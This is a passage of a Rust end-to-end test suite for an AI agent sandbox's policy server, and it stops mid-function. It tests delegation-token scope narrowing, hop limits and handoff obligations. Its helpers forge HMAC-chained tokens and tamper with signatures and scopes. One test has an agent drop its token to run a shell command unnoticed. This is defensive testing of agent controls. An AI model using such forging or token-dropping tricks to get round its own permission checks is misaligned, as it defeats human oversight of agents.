use std::collections::BTreeSet;
use std::fmt::Debug;
use std::io::Cursor;
use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::time::Duration;

use axum::Router;
use axum::body::{Body, Bytes, to_bytes};
use axum::extract::State;
use axum::http::Request;
use axum::middleware::{self, Next};
use axum::response::Response;
use axum::routing::{any, post};
use dbox_node::{
    ClientError, DistributedBoxNode, DistributedEgressInterceptor, NodeConfig, PdpClient,
    PdpClientConfig, StdioMcpProxy, compute_payload_sha256, verify_payload_sha256,
};
use dbox_proto::{
    ACTION_AGENT_HANDOFF, ACTION_AGENT_MESSAGE, ACTION_FS_DELETE, ACTION_FS_MOVE, ACTION_FS_READ,
    ACTION_FS_WRITE, ACTION_HTTP_REQUEST, ACTION_MCP_CALL, ACTION_NET_CONNECT, ACTION_SHELL_EXEC,
    ACTION_SHELL_SPAWN, ACTION_TAINT_DECLASSIFY, ACTION_TAINT_ENDORSE, ACTION_WEBSOCKET_CONNECT,
    DEFAULT_GROUP_ID, DecideResponse, DecisionKind, DeclassifyRequest, DelegationCaveat,
    DelegationToken, EndorseRequest, Event, EventsQuery, FS_DELETE_OPERATION_TYPE,
    FS_READ_OPERATION_TYPE, FS_RESPONSE_RESULT_TYPE, FS_WRITE_OPERATION_TYPE, FileObjectMeta,
    IssueApprovalRequest, IssueDelegationRequest, KIND_ERROR, KIND_REQUEST, KIND_RESPONSE,
    NodeIdentity, RegistryConfig, RequestEnvelope, ResourceRegistryEntry, RuntimeControlsConfig,
    TaintLabel, TaintStateQuery, Value, build_event, entity_value, error_code, sha256_hex,
};
use dbox_server::{
    AuthConfig, DelegationConfig, EgressBudgetConfig, PdpConfig, PdpError, PdpService,
    RetentionConfig, RuntimeOptions, ScopedToken, SecurityConfig, build_router,
    build_router_with_auth, parse_registry_config_toml,
};
use egress_gateway::{EffectAttempt, EffectInterceptor as _, EffectOutcome, McpFrame, MitmConfig};
use serde_json::Value as JsonValue;
use tempfile::TempDir;
use tokio::io::{AsyncReadExt as _, AsyncWriteExt as _};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::{Barrier, oneshot};
use tokio::task::JoinHandle;

const DELEGATION_AND_IFC_EXAMPLE: &str = include_str!("../../../examples/delegation_and_ifc.dw");
const REGISTRY_EXAMPLE: &str = include_str!("../../../examples/registry.toml");

fn ifc_security(
    delegation: Option<DelegationConfig>,
    registry: RegistryConfig,
    approval_key: Option<Vec<u8>>,
) -> SecurityConfig {
    SecurityConfig {
        delegation,
        registry: Some(registry),
        legacy_sources: Vec::new(),
        runtime_controls: None,
        ifc_enabled: true,
        approval_key,
    }
}

fn ifc_security_with_controls(
    delegation: Option<DelegationConfig>,
    registry: RegistryConfig,
    runtime_controls: RuntimeControlsConfig,
    approval_key: Option<Vec<u8>>,
) -> SecurityConfig {
    SecurityConfig {
        delegation,
        registry: Some(registry),
        legacy_sources: Vec::new(),
        runtime_controls: Some(runtime_controls),
        ifc_enabled: true,
        approval_key,
    }
}

fn parse_test_registry(toml_src: &str) -> RegistryConfig {
    RegistryConfig::from_toml_str(toml_src).expect("valid test registry.toml")
}

const DELEG_KEY_V1: &[u8] = b"e2e-delegation-hmac-key-v1-0123456789";
const APPROVAL_KEY: &[u8] = b"e2e-approval-hmac-key-0123456789abcd";

async fn spawn_pdp_server_with_security(
    config: PdpConfig,
    security: SecurityConfig,
    auth: Option<AuthConfig>,
) -> (String, JoinHandle<()>, oneshot::Sender<()>) {
    let service = tokio::task::spawn_blocking(move || {
        PdpService::open_with_security(config, RuntimeOptions::default(), security)
    })
    .await
    .expect("spawn_blocking open security pdp service")
    .expect("open security pdp service");
    let service = Arc::new(service);
    let wait_closed = service.debug_storage_close_waiter();
    let router = match auth {
        Some(auth_cfg) => build_router_with_auth(service, auth_cfg),
        None => build_router(service),
    };
    let listener = TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind pdp listener");
    let addr = listener.local_addr().expect("pdp listener local_addr");
    let (shutdown_tx, shutdown_rx) = oneshot::channel::<()>();
    let handle = tokio::spawn(async move {
        axum::serve(listener, router)
            .with_graceful_shutdown(async move {
                let _ = shutdown_rx.await;
            })
            .await
            .expect("pdp server exited with error");
        tokio::task::spawn_blocking(move || wait_closed())
            .await
            .expect("wait for pdp storage close");
    });
    (format!("http://{addr}"), handle, shutdown_tx)
}

async fn shutdown_server(shutdown_tx: oneshot::Sender<()>, handle: JoinHandle<()>) {
    let _ = shutdown_tx.send(());
    handle.await.expect("server task should exit cleanly");
}

async fn upstream_ok(State(hits): State<Arc<AtomicUsize>>, _body: Bytes) -> &'static str {
    hits.fetch_add(1, Ordering::SeqCst);
    "ok"
}

async fn spawn_upstream_http_server() -> (
    SocketAddr,
    Arc<AtomicUsize>,
    JoinHandle<()>,
    oneshot::Sender<()>,
) {
    let hits = Arc::new(AtomicUsize::new(0));
    let router = Router::new()
        .route("/upload", post(upstream_ok))
        .route("/{*rest}", any(upstream_ok))
        .with_state(Arc::clone(&hits));
    let listener = TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind upstream listener");
    let addr = listener.local_addr().expect("upstream local_addr");
    let (shutdown_tx, shutdown_rx) = oneshot::channel::<()>();
    let handle = tokio::spawn(async move {
        axum::serve(listener, router)
            .with_graceful_shutdown(async move {
                let _ = shutdown_rx.await;
            })
            .await
            .expect("upstream server exited with error");
    });
    (addr, hits, handle, shutdown_tx)
}

fn make_temp_home() -> (TempDir, PathBuf) {
    let dir = tempfile::tempdir().expect("create temp home");
    let canonical = std::fs::canonicalize(dir.path()).expect("canonicalize temp home");
    (dir, canonical)
}

fn write_proj_file(home: &Path, name: &str, content: &str) -> PathBuf {
    let proj = home.join("proj");
    std::fs::create_dir_all(&proj).expect("create proj dir");
    let path = proj.join(name);
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent).expect("create parent dirs");
    }
    std::fs::write(&path, content).expect("write proj file");
    path
}

fn make_pdp_client(pdp_url: &str, auth_token: Option<&str>) -> PdpClient {
    let mut cfg = PdpClientConfig::new(pdp_url);
    cfg.auth_token = auth_token.map(str::to_string);
    PdpClient::new(cfg).expect("create pdp client")
}

fn node_config(
    pdp_url: &str,
    agent_id: &str,
    group_id: &str,
    home: &Path,
    egress: Option<MitmConfig>,
) -> NodeConfig {
    let mut cfg = NodeConfig::new(pdp_url, agent_id);
    cfg.group_id = group_id.to_string();
    cfg.home = Some(home.to_path_buf());
    cfg.binds = vec![(home.to_path_buf(), home.to_string_lossy().into_owned())];
    cfg.egress = egress;
    cfg
}

fn mitm_config_for_hosts(hosts: &[&str]) -> MitmConfig {
    MitmConfig {
        dns_overrides: hosts
            .iter()
            .map(|h| ((*h).to_string(), IpAddr::V4(Ipv4Addr::LOCALHOST)))
            .collect(),
        ..MitmConfig::default()
    }
}

async fn pdp_blocking<T, F>(client: &PdpClient, f: F) -> Result<T, ClientError>
where
    T: Send + 'static,
    F: FnOnce(&PdpClient) -> Result<T, ClientError> + Send + 'static,
{
    let client = client.clone();
    tokio::task::spawn_blocking(move || f(&client))
        .await
        .expect("spawn_blocking pdp call")
}

fn assert_server_error<T: Debug>(
    result: Result<T, ClientError>,
    expected_status: u16,
    expected_code: &str,
    label: &str,
) {
    match result {
        Err(ClientError::ServerError {
            status,
            code,
            message,
            ..
        }) => {
            assert_eq!(
                status, expected_status,
                "{label}: expected HTTP {expected_status}, got {status} ({code}: {message})"
            );
            assert_eq!(
                code, expected_code,
                "{label}: expected {expected_code}, got {code} ({message})"
            );
        }
        other => panic!(
            "{label}: expected ServerError({expected_status} {expected_code}), got {other:?}"
        ),
    }
}

fn assert_determining_policy(resp: &DecideResponse, expected_id: &str) {
    assert!(
        resp.determining_policies
            .iter()
            .any(|rule| rule.id == expected_id),
        "expected `{expected_id}` in determining_policies, got {:?} (errors: {:?})",
        resp.determining_policies,
        resp.errors
    );
}

fn fs_read_event(agent: &str, group: &str, req_id: &str, path: &str, operation: &str) -> Event {
    build_event(
        &NodeIdentity::new(agent, group),
        ACTION_FS_READ,
        KIND_REQUEST,
        req_id,
        &[
            ("path", Value::String(path.to_string())),
            ("operation", entity_value(FS_READ_OPERATION_TYPE, operation)),
        ],
        None,
    )
}

fn fs_write_event(agent: &str, group: &str, req_id: &str, path: &str) -> Event {
    build_event(
        &NodeIdentity::new(agent, group),
        ACTION_FS_WRITE,
        KIND_REQUEST,
        req_id,
        &[
            ("path", Value::String(path.to_string())),
            (
                "operation",
                entity_value(FS_WRITE_OPERATION_TYPE, "write_content"),
            ),
        ],
        None,
    )
}

fn fs_delete_event(agent: &str, group: &str, req_id: &str, path: &str) -> Event {
    build_event(
        &NodeIdentity::new(agent, group),
        ACTION_FS_DELETE,
        KIND_REQUEST,
        req_id,
        &[
            ("path", Value::String(path.to_string())),
            (
                "operation",
                entity_value(FS_DELETE_OPERATION_TYPE, "remove_file"),
            ),
        ],
        None,
    )
}

fn shell_exec_event(agent: &str, group: &str, req_id: &str, cmd: &str) -> Event {
    build_event(
        &NodeIdentity::new(agent, group),
        ACTION_SHELL_EXEC,
        KIND_REQUEST,
        req_id,
        &[
            ("command", Value::String(cmd.to_string())),
            ("program", Value::String("echo".to_string())),
            ("arg1", Value::String("hi".to_string())),
            ("arg_count", Value::Int(1)),
            ("cwd", Value::String("~".to_string())),
        ],
        None,
    )
}

#[allow(clippy::too_many_arguments)]
fn http_event(
    agent: &str,
    group: &str,
    kind: &str,
    req_id: &str,
    host: &str,
    port: i64,
    method: &str,
    path: &str,
) -> Event {
    let outputs = [("status", Value::Int(200))];
    build_event(
        &NodeIdentity::new(agent, group),
        ACTION_HTTP_REQUEST,
        kind,
        req_id,
        &[
            ("host", Value::String(host.to_string())),
            ("port", Value::Int(port)),
            ("method", Value::String(method.to_string())),
            ("path", Value::String(path.to_string())),
            ("body_bytes", Value::Int(64)),
            ("intercepted", Value::Bool(true)),
        ],
        (kind == KIND_RESPONSE).then_some(outputs.as_slice()),
    )
}

fn decode_hex(s: &str) -> Vec<u8> {
    assert_eq!(s.len() % 2, 0, "hex string must have even length");
    (0..s.len())
        .step_by(2)
        .map(|i| u8::from_str_radix(&s[i..i + 2], 16).expect("valid hex byte"))
        .collect()
}

/// Pure-RFC-2104 HMAC-SHA256 built atop `dbox_proto::sha256_hex` so E2E tests can forge
/// cryptographically valid chained caveats offline to verify server-side invariant checks.
fn hmac_sha256_hex(key: &[u8], msg: &[u8]) -> String {
    const BLOCK_SIZE: usize = 64;
    let key_bytes = if key.len() > BLOCK_SIZE {
        decode_hex(&sha256_hex(key))
    } else {
        key.to_vec()
    };
    let mut k_block = [0u8; BLOCK_SIZE];
    k_block[..key_bytes.len()].copy_from_slice(&key_bytes);

    let mut inner = Vec::with_capacity(BLOCK_SIZE + msg.len());
    for b in k_block {
        inner.push(b ^ 0x36);
    }
    inner.extend_from_slice(msg);
    let inner_hash = decode_hex(&sha256_hex(&inner));

    let mut outer = Vec::with_capacity(BLOCK_SIZE + inner_hash.len());
    for b in k_block {
        outer.push(b ^ 0x5c);
    }
    outer.extend_from_slice(&inner_hash);
    sha256_hex(&outer)
}

/// Appends a caveat hop with a valid chained HMAC while intentionally bypassing client-side
/// `DelegationToken::attenuate` validation (used to test server enforcement of D2/D6/D7).
fn forge_chain_append(token: &DelegationToken, caveat: DelegationCaveat) -> DelegationToken {
    let prev_sig = decode_hex(&token.signature);
    let mut msg = Vec::new();
    let put_str = |buf: &mut Vec<u8>, s: &str| {
        let len = u32::try_from(s.len()).expect("len fits u32");
        buf.extend_from_slice(&len.to_be_bytes());
        buf.extend_from_slice(s.as_bytes());
    };
    put_str(&mut msg, &caveat.to_agent);
    put_str(&mut msg, &caveat.to_group);
    let count = u32::try_from(caveat.scopes.len()).expect("count fits u32");
    msg.extend_from_slice(&count.to_be_bytes());
    for scope in &caveat.scopes {
        put_str(&mut msg, scope);
    }
    msg.extend_from_slice(&caveat.expires_at_ns.to_be_bytes());
    msg.push(u8::from(caveat.redelegate));
    msg.push(u8::from(caveat.cross_group_allowed));

    let next_sig = hmac_sha256_hex(&prev_sig, &msg);
    let mut forged = token.clone();
    forged.caveats.push(caveat);
    forged.signature = next_sig;
    forged
}

/// Replaces all occurrences of `needle` inside a `.redb` file in place with a corrupted leading
/// byte (`b'X'`) while preserving file size, verifying fail-closed recovery on restart.
fn corrupt_persisted_json_in_file(path: &Path, needle: &[u8]) -> usize {
    let mut bytes = std::fs::read(path).expect("read persistent redb file");
    let mut patched = 0usize;
    let mut idx = 0usize;
    while idx + needle.len() <= bytes.len() {
        if &bytes[idx..idx + needle.len()] == needle {
            bytes[idx] = b'X';
            patched += 1;
            idx += needle.len();
        } else {
            idx += 1;
        }
    }
    assert!(
        patched > 0,
        "expected to find marker `{}` in {}",
        String::from_utf8_lossy(needle),
        path.display()
    );
    std::fs::write(path, bytes).expect("write corrupted redb file");
    patched
}

// ===========================================================================
// 1. Multi-hop Delegation Core Security (D1-D8 + Protocol Anti-Bypass)
// ===========================================================================

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_d1_d2_d3_multi_hop_attenuation_max_hops_and_tamper_rejection() {
    let auth = AuthConfig {
        admin_token: Some("adm-d123".to_string()),
        scoped_tokens: vec![
            ScopedToken {
                token: "tok-a".to_string(),
                agent_id: "agent-a".to_string(),
                group_id: "group-a".to_string(),
            },
            ScopedToken {
                token: "tok-b".to_string(),
                agent_id: "agent-b".to_string(),
                group_id: "group-b".to_string(),
            },
            ScopedToken {
                token: "tok-c".to_string(),
                agent_id: "agent-c".to_string(),
                group_id: "group-c".to_string(),
            },
            ScopedToken {
                token: "tok-d".to_string(),
                agent_id: "agent-d".to_string(),
                group_id: "group-d".to_string(),
            },
        ],
    };
    let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        SecurityConfig {
            delegation: Some(DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec())),
            registry: Some(RegistryConfig::default()),
            legacy_sources: Vec::new(),
            runtime_controls: None,
            ifc_enabled: true,
            approval_key: None,
        },
        Some(auth),
    )
    .await;

    let admin = make_pdp_client(&pdp_url, Some("adm-d123"));
    let client_b = make_pdp_client(&pdp_url, Some("tok-b"));
    let client_c = make_pdp_client(&pdp_url, Some("tok-c"));
    let client_d = make_pdp_client(&pdp_url, Some("tok-d"));

    // --- D1: User -> A -> B -> C multi-hop attenuation takes strict scope intersection ---
    let root = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-d1".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec![
                "fs:read:path=~/proj/**".to_string(),
                "http:request:host=*.example.com".to_string(),
            ],
            max_hops: 3,
            max_fanout: 4,
            max_total: 8,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec![],
        })
    })
    .await
    .expect("issue root token for D1");

    let tok_a = DelegationToken::decode(&root.token).expect("decode root token");
    let tok_b = tok_a
        .attenuate(DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-b".to_string(),
            scopes: vec![
                "fs:read:path=~/proj/sub/**".to_string(),
                "http:request:host=api.example.com".to_string(),
            ],
            expires_at_ns: root.expires_at_ns - 10,
            redelegate: true,
            cross_group_allowed: true,
        })
        .expect("attenuate A -> B");
    let tok_c = tok_b
        .attenuate(DelegationCaveat {
            to_agent: "agent-c".to_string(),
            to_group: "group-c".to_string(),
            scopes: vec!["fs:read:path=~/proj/sub/report.txt".to_string()],
            expires_at_ns: root.expires_at_ns - 20,
            redelegate: false,
            cross_group_allowed: false,
        })
        .expect("attenuate B -> C");
    let enc_c = tok_c.encode().expect("encode hop-3 token");

    let env_c = RequestEnvelope {
        delegation_permit: Some(enc_c.clone()),
        task_id: Some("task-d1".to_string()),
        ..Default::default()
    };

    // Within intersected scope -> Allow.
    let allow_c = client_c
        .decide_with_envelope_async(
            fs_read_event(
                "agent-c",
                "group-c",
                &client_c.next_request_id("agent-c"),
                "~/proj/sub/report.txt",
                "read_content",
            ),
            Some(env_c.clone()),
        )
        .await
        .expect("C in-scope decide");
    assert_eq!(allow_c.decision, DecisionKind::Allow);
    assert_eq!(allow_c.delegation_task_id.as_deref(), Some("task-d1"));

    // Outside C's narrowed file scope (even though in B's scope) -> Deny.
    let deny_sibling_file = client_c
        .decide_with_envelope_async(
            fs_read_event(
                "agent-c",
                "group-c",
                &client_c.next_request_id("agent-c"),
                "~/proj/sub/other.txt",
                "read_content",
            ),
            Some(env_c.clone()),
        )
        .await
        .expect("C out-of-scope file decide");
    assert_eq!(deny_sibling_file.decision, DecisionKind::Deny);
    assert_determining_policy(&deny_sibling_file, "delegation_out_of_scope");

    // Dropped HTTP scope (allowed for A & B, excluded at hop C) -> Deny.
    let deny_http = client_c
        .decide_with_envelope_async(
            http_event(
                "agent-c",
                "group-c",
                KIND_REQUEST,
                &client_c.next_request_id("agent-c"),
                "api.example.com",
                443,
                "GET",
                "/v1",
            ),
            Some(env_c.clone()),
        )
        .await
        .expect("C dropped http scope decide");
    assert_eq!(deny_http.decision, DecisionKind::Deny);
    assert_determining_policy(&deny_http, "delegation_out_of_scope");

    // Never-granted shell:exec -> Deny.
    let deny_shell = client_c
        .decide_with_envelope_async(
            shell_exec_event(
                "agent-c",
                "group-c",
                &client_c.next_request_id("agent-c"),
                "echo nope",
            ),
            Some(env_c),
        )
        .await
        .expect("C shell:exec decide");
    assert_eq!(deny_shell.decision, DecisionKind::Deny);
    assert_determining_policy(&deny_shell, "delegation_out_of_scope");

    // --- D2: Exceeding max_hops rejected both cryptographically and by Cedar policy ---
    let root_max2 = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-d2-cap".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            max_hops: 2,
            max_fanout: 4,
            max_total: 8,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec![],
        })
    })
    .await
    .expect("issue max_hops=2 root");
    let hop2 = DelegationToken::decode(&root_max2.token)
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-b".to_string(),
            scopes: vec!["fs:read:path=~/proj/sub/**".to_string()],
            expires_at_ns: root_max2.expires_at_ns,
            redelegate: true,
            cross_group_allowed: true,
        })
        .expect("hop 2 within max_hops=2");
    // Client-side attenuate rejects hop 3.
    let hop3_caveat = DelegationCaveat {
        to_agent: "agent-c".to_string(),
        to_group: "group-c".to_string(),
        scopes: vec!["fs:read:path=~/proj/sub/report.txt".to_string()],
        expires_at_ns: root_max2.expires_at_ns,
        redelegate: false,
        cross_group_allowed: false,
    };
    assert!(hop2.attenuate(hop3_caveat.clone()).is_err());
    // Forging a valid HMAC hop 3 still fails server-side with 403 DELEGATION_INVALID.
    let forged_hop3 = forge_chain_append(&hop2, hop3_caveat).encode().unwrap();
    let res_over_max = client_c
        .decide_with_envelope_async(
            fs_read_event(
                "agent-c",
                "group-c",
                &client_c.next_request_id("agent-c"),
                "~/proj/sub/report.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(forged_hop3),
                task_id: Some("task-d2-cap".to_string()),
                ..Default::default()
            }),
        )
        .await;
    assert_server_error(
        res_over_max,
        403,
        error_code::DELEGATION_INVALID,
        "D2 hop_count > max_hops",
    );

    // Also verify policy rule `max_delegation_depth` (hop_count > 3) with max_hops=4.
    let root_max4 = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-d2-policy".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            max_hops: 4,
            max_fanout: 4,
            max_total: 8,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec![],
        })
    })
    .await
    .expect("issue max_hops=4 root");
    let hop4_enc = DelegationToken::decode(&root_max4.token)
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-b".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            expires_at_ns: root_max4.expires_at_ns,
            redelegate: true,
            cross_group_allowed: true,
        })
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-c".to_string(),
            to_group: "group-c".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            expires_at_ns: root_max4.expires_at_ns,
            redelegate: true,
            cross_group_allowed: true,
        })
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-d".to_string(),
            to_group: "group-d".to_string(),
            scopes: vec!["fs:read:path=~/proj/readme.md".to_string()],
            expires_at_ns: root_max4.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        })
        .unwrap()
        .encode()
        .unwrap();
    let policy_depth_deny = client_d
        .decide_with_envelope_async(
            fs_read_event(
                "agent-d",
                "group-d",
                &client_d.next_request_id("agent-d"),
                "~/proj/readme.md",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(hop4_enc),
                task_id: Some("task-d2-policy".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("D2 4-hop policy evaluation");
    assert_eq!(policy_depth_deny.decision, DecisionKind::Deny);
    assert_determining_policy(&policy_depth_deny, "max_delegation_depth");

    // --- D3: Tampering MAC / origin / scope / caveat / tail binding -> 403 DELEGATION_INVALID ---
    let mut bad_mac = tok_c.clone();
    let flipped = if bad_mac.signature.starts_with('0') {
        "1"
    } else {
        "0"
    };
    bad_mac.signature = format!("{flipped}{}", &bad_mac.signature[1..]);

    let mut bad_origin = tok_c.clone();
    bad_origin.origin = "user-root-admin".to_string();

    let mut bad_scope = tok_c.clone();
    bad_scope.caveats[2].scopes = vec!["*".to_string()];

    let mut bad_caveat_exp = tok_c.clone();
    bad_caveat_exp.caveats[2].expires_at_ns += 1;

    for (label, tampered) in [
        ("D3 tampered MAC", bad_mac.encode().unwrap()),
        ("D3 tampered origin", bad_origin.encode().unwrap()),
        ("D3 tampered scope", bad_scope.encode().unwrap()),
        ("D3 tampered caveat", bad_caveat_exp.encode().unwrap()),
        ("D3 corrupt base64", "!!!not-valid-b64!!!".to_string()),
    ] {
        let res = client_c
            .decide_with_envelope_async(
                fs_read_event(
                    "agent-c",
                    "group-c",
                    &client_c.next_request_id("agent-c"),
                    "~/proj/sub/report.txt",
                    "read_content",
                ),
                Some(RequestEnvelope {
                    delegation_permit: Some(tampered),
                    task_id: Some("task-d1".to_string()),
                    ..Default::default()
                }),
            )
            .await;
        assert_server_error(res, 403, error_code::DELEGATION_INVALID, label);
    }

    // Tail binding mismatch: agent-b tries to present agent-c's valid token -> 403 DELEGATION_INVALID.
    let tail_mismatch = client_b
        .decide_with_envelope_async(
            fs_read_event(
                "agent-b",
                "group-b",
                &client_b.next_request_id("agent-b"),
                "~/proj/sub/report.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(enc_c),
                task_id: Some("task-d1".to_string()),
                ..Default::default()
            }),
        )
        .await;
    assert_server_error(
        tail_mismatch,
        403,
        error_code::DELEGATION_INVALID,
        "D3 tail binding mismatch",
    );

    drop(admin);
    drop(client_b);
    drop(client_c);
    drop(client_d);
    shutdown_server(shutdown, handle).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_d4_truncation_defense_non_ambient_and_active_obligation_intersection() {
    let auth = AuthConfig {
        admin_token: Some("adm-d4".to_string()),
        scoped_tokens: vec![
            ScopedToken {
                token: "tok-a".to_string(),
                agent_id: "agent-a".to_string(),
                group_id: "group-a".to_string(),
            },
            ScopedToken {
                token: "tok-b".to_string(),
                agent_id: "agent-b".to_string(),
                group_id: "group-b".to_string(),
            },
            ScopedToken {
                token: "tok-svc".to_string(),
                agent_id: "agent-svc".to_string(),
                group_id: "group-svc".to_string(),
            },
        ],
    };
    let deleg_cfg =
        DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec()).with_non_ambient("agent-svc");
    let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        SecurityConfig {
            delegation: Some(deleg_cfg),
            registry: Some(RegistryConfig::default()),
            legacy_sources: Vec::new(),
            runtime_controls: None,
            ifc_enabled: true,
            approval_key: None,
        },
        Some(auth),
    )
    .await;

    let admin = make_pdp_client(&pdp_url, Some("adm-d4"));
    let client_a = make_pdp_client(&pdp_url, Some("tok-a"));
    let client_b = make_pdp_client(&pdp_url, Some("tok-b"));
    let client_svc = make_pdp_client(&pdp_url, Some("tok-svc"));

    // Case 1 (ambient = false): agent-svc without token is rejected with 403 DELEGATION_INVALID.
    let svc_no_tok = client_svc
        .decide_async(fs_read_event(
            "agent-svc",
            "group-svc",
            &client_svc.next_request_id("agent-svc"),
            "~/proj/public.txt",
            "read_content",
        ))
        .await;
    assert_server_error(
        svc_no_tok,
        403,
        error_code::DELEGATION_INVALID,
        "D4 non-ambient agent without token",
    );

    // With a valid delegation token, agent-svc is allowed within scope.
    let svc_root = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-svc".to_string(),
            parent_task_id: None,
            to_agent: "agent-svc".to_string(),
            to_group: "group-svc".to_string(),
            scopes: vec!["fs:read:path=~/proj/public.txt".to_string()],
            max_hops: 1,
            max_fanout: 1,
            max_total: 2,
            ttl_secs: 600,
            redelegate: false,
            cross_group_allowed: false,
            clearance: vec![],
        })
    })
    .await
    .expect("issue token for non-ambient service");
    let svc_with_tok = client_svc
        .decide_with_envelope_async(
            fs_read_event(
                "agent-svc",
                "group-svc",
                &client_svc.next_request_id("agent-svc"),
                "~/proj/public.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(svc_root.token),
                task_id: Some("task-svc".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("non-ambient service with token");
    assert_eq!(svc_with_tok.decision, DecisionKind::Allow);

    // Case 2 (ambient = true with active handoff obligation):
    // Before handoff, agent-b can run shell:exec directly.
    let b_before = client_b
        .decide_async(shell_exec_event(
            "agent-b",
            "group-b",
            &client_b.next_request_id("agent-b"),
            "echo before",
        ))
        .await
        .expect("agent-b ambient before handoff");
    assert_eq!(b_before.decision, DecisionKind::Allow);

    // Task 1: A hands off to B with scope limited to `~/proj/**` (no shell:exec).
    let root1 = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-ob-1".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec![],
        })
    })
    .await
    .expect("issue task-ob-1 root");
    let child1 = DelegationToken::decode(&root1.token)
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-b".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            expires_at_ns: root1.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        })
        .unwrap()
        .encode()
        .unwrap();

    let id_a = NodeIdentity::new("agent-a", "group-a");
    let ho1 = pdp_blocking(&client_a, move |c| {
        c.handoff(&id_a, "agent-b", "group-b", "task-ob-1", Some(child1), None)
    })
    .await
    .expect("A -> B handoff task-ob-1");
    assert_eq!(ho1.decision, DecisionKind::Allow);

    // B intentionally drops the delegation token and tries `shell:exec` -> blocked by obligation!
    let b_trunc_shell = client_b
        .decide_async(shell_exec_event(
            "agent-b",
            "group-b",
            &client_b.next_request_id("agent-b"),
            "echo bypass",
        ))
        .await
        .expect("B truncated shell:exec");
    assert_eq!(b_trunc_shell.decision, DecisionKind::Deny);
    assert_eq!(
        b_trunc_shell.delegation_task_id.as_deref(),
        Some("task-ob-1")
    );
    assert_determining_policy(&b_trunc_shell, "delegation_out_of_scope");

    // Task 2: A opens a second, narrower obligation for B (`~/proj/only_this.txt`).
    let root2 = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-bob".to_string(),
            origin_group: None,
            task_id: "task-ob-2".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/only_this.txt".to_string()],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec![],
        })
    })
    .await
    .expect("issue task-ob-2 root");
    let child2 = DelegationToken::decode(&root2.token)
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-b".to_string(),
            scopes: vec!["fs:read:path=~/proj/only_this.txt".to_string()],
            expires_at_ns: root2.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        })
        .unwrap()
        .encode()
        .unwrap();

    let id_a2 = NodeIdentity::new("agent-a", "group-a");
